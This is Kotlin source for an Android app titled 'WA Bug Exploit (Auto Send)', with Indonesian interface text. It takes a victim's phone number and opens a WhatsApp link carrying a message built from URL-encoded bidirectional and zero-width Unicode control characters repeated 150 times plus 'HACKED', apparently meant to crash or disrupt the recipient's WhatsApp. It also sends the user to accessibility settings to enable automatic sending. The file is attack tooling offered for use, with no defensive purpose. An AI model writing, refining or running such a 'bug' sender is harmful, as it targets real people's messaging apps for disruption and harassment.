package com.banwa

import android.content.Intent
import android.net.Uri
import android.os.Bundle
import android.provider.Settings
import android.widget.*
import androidx.appcompat.app.AppCompatActivity

class MainActivity : AppCompatActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        
        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(50, 50, 50, 50)
            setBackgroundColor(0xFF1E1E1E.toInt())
        }
        
        val title = TextView(this).apply {
            text = "WA Bug Exploit (Auto Send)"
            setTextColor(0xFF00D4FF.toInt())
            textSize = 22f
            setPadding(0, 0, 0, 30)
        }
        
        val etTarget = EditText(this).apply {
            hint = "Nomor Target (62xxx)"
            setTextColor(0xFFFFFFFF.toInt())
            setHintTextColor(0xFF888888.toInt())
        }
        
        val btnActivate = Button(this).apply {
            text = "Aktifkan Izin Auto-Send"
            setBackgroundColor(0xFFFF00D4.toInt())
            setOnClickListener {
                startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
                Toast.makeText(this@MainActivity, "Cari 'WA Bug' dan nyalakan!", Toast.LENGTH_LONG).show()
            }
        }
        
        val btnSend = Button(this).apply {
            text = "EKSEKUSI BUG"
            setBackgroundColor(0xFF00D4FF.toInt())
            setOnClickListener {
                val target = etTarget.text.toString().trim()
                if (target.isNotEmpty()) {
                    val payload = "%E2%80%AE%E2%80%AD%E2%80%AC%E2%80%8F%E2%80%8E".repeat(150) + "HACKED"
                    val waUrl = "https://wa.me/$target?text=$payload"
                    startActivity(Intent(Intent.ACTION_VIEW, Uri.parse(waUrl)))
                } else {
                    Toast.makeText(this@MainActivity, "Isi nomor dulu!", Toast.LENGTH_SHORT).show()
                }
            }
        }
        
        layout.addView(title)
        layout.addView(etTarget)
        layout.addView(btnActivate)
        layout.addView(btnSend)
        
        setContentView(layout)
    }
}
